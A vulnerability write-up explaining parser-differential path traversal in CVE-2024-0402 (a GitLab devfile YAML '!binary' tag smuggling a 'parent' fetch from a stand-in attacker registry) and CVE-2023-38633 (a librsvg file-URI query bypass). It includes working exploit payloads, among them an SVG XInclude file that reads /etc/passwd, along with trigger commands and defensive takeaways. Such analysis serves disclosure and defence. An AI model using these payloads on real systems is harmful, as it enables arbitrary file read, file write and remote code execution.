# Dual Parser Inconsistency Path Traversal

CVEs: CVE-2024-0402, CVE-2023-38633

## Overview

Dual parser inconsistency: two parsers for same input — one for validation, one for execution. Different interpretations → payload passes security check but causes unintended behavior.

| | Variant 1 | Variant 2 |
|---|---|---|
| **CVE** | CVE-2024-0402 | CVE-2023-38633 |
| **Format** | YAML (devfile) | URL in SVG XInclude |
| **Validation** | Ruby Psych | Rust `url` crate |
| **Execution** | Go `gopkg.in/yaml.v3` | GLib `GFile::for_uri` |
| **Differential** | `!binary` decoded by Ruby, dropped by Go | Query string treated as path by GLib, stripped by Rust |
| **Impact** | Arbitrary file write → RCE | Arbitrary file read |

---

## Indicators of Vulnerability

- App accepts user-supplied structured docs (YAML, SVG, XML) with external refs/file paths
- Validation + processing in different languages/libraries
- File extraction uses `filepath.Clean` without prefix check
- Server-side SVG via librsvg (libvips, Sharp/Node, GdkPixbuf, Inkscape)
- `file://` URIs from user paths passed to GLib
- SAST suppressions (`// nosec`, `#nosec G304`) on file path warnings

---

## Variant 1: Cross-Language YAML Parser Differential (CVE-2024-0402)

**Attack Chain:**
1. YAML `!binary` tag: Ruby decodes to binary blob (not `parent`), Go reads as literal `parent`
2. Ruby `parent` filter doesn't trigger → validation passes
3. Go processes smuggled `parent` → fetches tar.gz from attacker OCI registry
4. Registry library extracts tar.gz with `filepath.Clean` no prefix check → `../` traversal
5. Arbitrary file write

**YAML `!binary` differential:**
```yaml
test: non-binary
!binary dGVzdA==: binary
```
- **Ruby (Psych):** Decodes `!binary dGVzdA==` to binary string, distinct key from `test`
- **Go (yaml.v3):** Drops `!binary` tag, treats key as literal `dGVzdA==`

Encoding `parent` (base64 = `cGFyZW50`):
```yaml
whatever: is here
!binary cGFyZW50: hehehe injected
```
- **Ruby:** `{"whatever"=>"is here", "\xA5\xAA\xDE\x9E"=>"hehehe injected"}` — no `parent`, passes
- **Go:** `{parent: "hehehe injected", whatever: "is here"}` — `parent` triggers fetch

**Ruby validation bypassed:**
```ruby
return err(_("Inheriting from 'parent' is not yet supported")) if devfile['parent']
# devfile['parent'] returns nil for binary blob key → check passes
```

**Vulnerable Go extraction:**
```go
// filepath.Clean does NOT prevent relative traversal for relative paths
// "../../../tmp/test" returned unchanged
target := path.Join(targetDir, filepath.Clean(header.Name))
w, err := os.OpenFile(target, os.O_CREATE|os.O_RDWR, os.FileMode(header.Mode))
// gosec rule G304 suppressed here
```

**Full exploit devfile:**
```yaml
schemaVersion: 2.2.0
!binary cGFyZW50:
    id: malicious-devfile
    registryUrl: https://attacker-controlled-registry.example.com
```

Attacker OCI registry serves tar.gz with `../` entries → arbitrary file writes.

**Notes:**
- `!!binary` (global) vs `!binary` (local) differs across YAML parsers — test both
- `filepath.Clean` safe for absolute paths, NOT relative traversal
- CVE-2023-49569 in go-git = alt exploitation for devfile `uri` parent
- Fixed in platform's January 2024 release

---

## Variant 2: URL Scheme Parser Differential (CVE-2023-38633)

Affected: **librsvg**, downstream **libvips**, **Sharp** (Node), **GdkPixbuf**, **Inkscape**.

Librsvg validates external URL refs in SVGs:
- Refs use same scheme as document (`file:`)
- Path in same dir/subdir (prefix check)
- `http:`/remote rejected

**Parser mismatch:**
- **Validation (Rust `url`):** Parses `file:///foo/bar/.?../../../etc/passwd` as path=`/foo/bar/.`, query=`../../../etc/passwd`. Query ignored for path validation.
- **Loading (GLib `GFile::for_uri`):** Treats `?` as path, resolves `../`.

**Bypass payload:**
```
.?../../../../../../../etc/passwd
```
- `.` → current dir; passes canonicalization + same-dir check
- `?` → Rust treats rest as query (stripped for validation)
- `../../../../../../../etc/passwd` → GLib resolves traversal at load

**SVG XInclude payload:**
```xml
<?xml version="1.0" encoding="UTF-8" standalone="no" ?>
<svg width="300" height="300" xmlns:xi="http://www.w3.org/2001/XInclude">
  <rect width="300" height="300" style="fill:rgb(255,204,204);" />
  <text x="0" y="100">
    <xi:include
      href=".?../../../../../../../etc/passwd"
      parse="text"
      encoding="ASCII"
    >
      <xi:fallback>file not found</xi:fallback>
    </xi:include>
  </text>
</svg>
```

**Trigger:**
```bash
rsvg-convert poc.svg > poc.png
vipsthumbnail poc.svg -o poc.png
# sharp('poc.svg').png().toFile('poc.png')
```

**Notes:**
- Only `file://` exploitable; `data:`/`resource:` not affected
- `/proc/self/environ` fails (NUL bytes)
- Fixed in librsvg MR 861 (July 2023)

---

## Validation

```bash
# Variant 1 — File Write
ls -la /var/opt/gitlab/gitlab-rails/canary-write-test

# Variant 2 — File Read
rsvg-convert poc.svg -o poc.png
rsvg-convert poc.svg -o - | strings | grep root
```

---

## Key Takeaways

1. **Validation and execution must use same parser.** Audit pipelines validating with one library, consuming with another.
2. **`filepath.Clean` doesn't prevent relative traversal** — only normalizes absolute. Always follow with `strings.HasPrefix(cleaned, allowedBase)`.
3. **YAML tag behavior parser-specific** — `!binary` (local) and `!!binary` (global) vary across Ruby Psych, Go yaml.v3, Python PyYAML.
4. **`file://` query-string handling implementation-defined** — spec ambiguous. User input passed to multiple libraries = suspect.
5. **SAST suppressions warrant scrutiny** — `// nosec G304` may hide real vuln.
6. **Severity P1** — V1 = file write → RCE. V2 = file read → cred theft. Both bypass explicit security controls.
